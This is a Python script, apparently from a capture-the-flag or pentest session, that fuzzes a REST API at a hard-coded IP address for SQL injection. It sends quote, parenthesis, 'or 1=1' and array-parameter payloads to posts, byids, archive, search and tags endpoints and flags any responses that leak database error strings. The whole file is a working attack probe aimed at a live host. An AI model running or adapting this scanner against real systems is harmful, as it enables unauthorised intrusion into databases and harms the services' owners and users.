# -*- coding: utf-8 -*-
"""Probe the REST API params the docs claim are normalized: omit / byids / archive / per_page / q."""
import time, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}


def req(path, tries=3):
    last = None
    for i in range(tries):
        try:
            return requests.get(BASE + path, headers=UA, timeout=25)
        except Exception as e:
            last = e
            time.sleep(0.7 * (i + 1))
    return last


def probe(label, path):
    r = req(path)
    if not hasattr(r, "text"):
        print("%-42s CONN-FAIL %s" % (label, r)); return
    t = r.text
    bad = [k for k in ("SQLSTATE", "syntax error", "Uncaught", "Warning", "Fatal error", "no such column", "unrecognized token") if k in t]
    print("%-42s %s len=%-5d %s | %s" % (label, r.status_code, len(t), ("HIT:" + ",".join(bad)) if bad else "", t[:180].replace("\n", " ")))


API = "/lp-json/lp/v2"
cases = [
    ("posts?omit=1", API + "/posts?omit=1"),
    ("posts?omit=1,2", API + "/posts?omit=1,2"),
    ("posts?omit=1)", API + "/posts?omit=1)"),
    ("posts?omit=1%27", API + "/posts?omit=1%27"),
    ("posts?omit=1a", API + "/posts?omit=1a"),
    ("posts?omit[]=1", API + "/posts?omit[]=1"),
    ("posts?omit=1 or 1=1", API + "/posts?omit=1%20or%201=1"),
    ("posts?omit=1 and", API + "/posts?omit=1%20and"),
    ("posts?omit=-1", API + "/posts?omit=-1"),
    ("posts?omit=1e1", API + "/posts?omit=1e1"),
    ("posts?per_page=2", API + "/posts?per_page=2"),
    ("posts?per_page=2%27", API + "/posts?per_page=2%27"),
    ("posts?per_page=2)", API + "/posts?per_page=2)"),
    ("posts?per_page[]=2", API + "/posts?per_page[]=2"),
    ("posts?per_page=2a", API + "/posts?per_page=2a"),
    ("posts?per_page=2 or 1=1", API + "/posts?per_page=2%20or%201=1"),
    ("byids?ids=1", API + "/byids?ids=1"),
    ("byids?ids=1)", API + "/byids?ids=1)"),
    ("byids?ids=1%27", API + "/byids?ids=1%27"),
    ("byids?ids=1a", API + "/byids?ids=1a"),
    ("byids?ids=1 or 1=1", API + "/byids?ids=1%20or%201=1"),
    ("byids?ids=1,2,3", API + "/byids?ids=1,2,3"),
    ("archive?year=2026", API + "/archive?year=2026"),
    ("archive?year=2026)", API + "/archive?year=2026)"),
    ("archive?year=2026%27", API + "/archive?year=2026%27"),
    ("archive?year=2026a", API + "/archive?year=2026a"),
    ("archive?year=2026 or 1=1", API + "/archive?year=2026%20or%201=1"),
    ("archive?year[]=2026", API + "/archive?year[]=2026"),
    ("search?q=a", API + "/search?q=a"),
    ("search?q=a%27", API + "/search?q=a%27"),
    ("search?q=a)", API + "/search?q=a)"),
    ("search?q=a%b", API + "/search?q=a%b"),
    ("search?q[]=a", API + "/search?q[]=a"),
    ("tags?per_page=1", API + "/tags?per_page=1"),
    ("tags?per_page=1%27", API + "/tags?per_page=1%27"),
]
for label, p in cases:
    probe(label, p)

print()
print("=== short /api alias")
for label, p in [("api/posts?omit=1')", "/api/posts?omit=1%27"),
                 ("api/posts?per_page=2')", "/api/posts?per_page=2%27"),
                 ("api/archive?year=2026')", "/api/archive?year=2026%27")]:
    probe(label, p)
